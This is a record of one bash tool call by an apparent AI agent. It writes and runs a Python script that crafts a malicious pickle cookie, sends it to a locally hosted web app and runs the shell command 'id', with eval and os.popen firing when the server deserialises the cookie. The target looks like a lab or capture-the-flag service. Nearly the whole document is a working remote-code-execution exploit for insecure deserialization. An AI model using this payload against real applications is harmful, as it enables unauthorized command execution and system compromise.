# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/pk8.py \u003c\u003c'PY'\nimport base64, http.client, struct\n\ndef bstr(s):\n    b = s.encode()\n    return b'X' + struct.pack('\u003cI', len(b)) + b\n\ndef payload_pickle(cmd):\n    # [ app.models.UrlObj(\u003ccmd output\u003e, 'http://x/') ]\n    p = b'\\x80\\x02'\n    p += b']'                                   # EMPTY_LIST\n    p += b'capp.models\\nUrlObj\\n'               # GLOBAL class\n    p += b'cbuiltins\\neval\\n'                   # GLOBAL eval\n    p += bstr(\"__import__('os').popen(%r).read()\" % cmd)\n    p += b'\\x85'                                # TUPLE1\n    p += b'R'                                   # REDUCE -\u003e output str\n    p += bstr('http://x/')\n    p += b'\\x86'                                # TUPLE2\n    p += b'R'                                   # REDUCE -\u003e UrlObj instance\n    p += b'a'                                   # APPEND\n    p += b'.'\n    return base64.b64encode(p).decode()\n\ndef post(cmd):\n    c = payload_pickle(cmd)\n    body = 'name=t8\u0026url=http%3A%2F%2Fexample.org%2F'\n    conn = http.client.HTTPConnection('127.0.0.1', 32966, timeout=30)\n    conn.request('POST', '/add', body=body, headers={\n      'Content-Type': 'application/x-www-form-urlencoded',\n      'Cookie': 'user=u1; bookmarks=' + c,\n      'Content-Length': str(len(body)),\n    })\n    r = conn.getresponse()\n    data = r.read().decode('utf-8','replace')\n    print('== cmd:', cmd, '| status', r.status)\n    for k, v in r.getheaders():\n        if k.lower() == 'set-cookie' and v.startswith('bookmarks='):\n            val = v.split('bookmarks=',1)[1].split(';')[0]\n            raw = base64.b64decode(val)\n            print('   raw pickle:', raw[:400])\n            print('   printable:', ''.join(chr(b) if 32 \u003c= b \u003c 127 else '.' for b in raw))\n    if r.status \u003e= 400:\n        print('   body:', data[:300])\n    conn.close()\n\npost('id')\nPY\npython3 /tmp/pk8.py","identifier":"crafted_pickle_cookie_echo","timeout":60}}
```

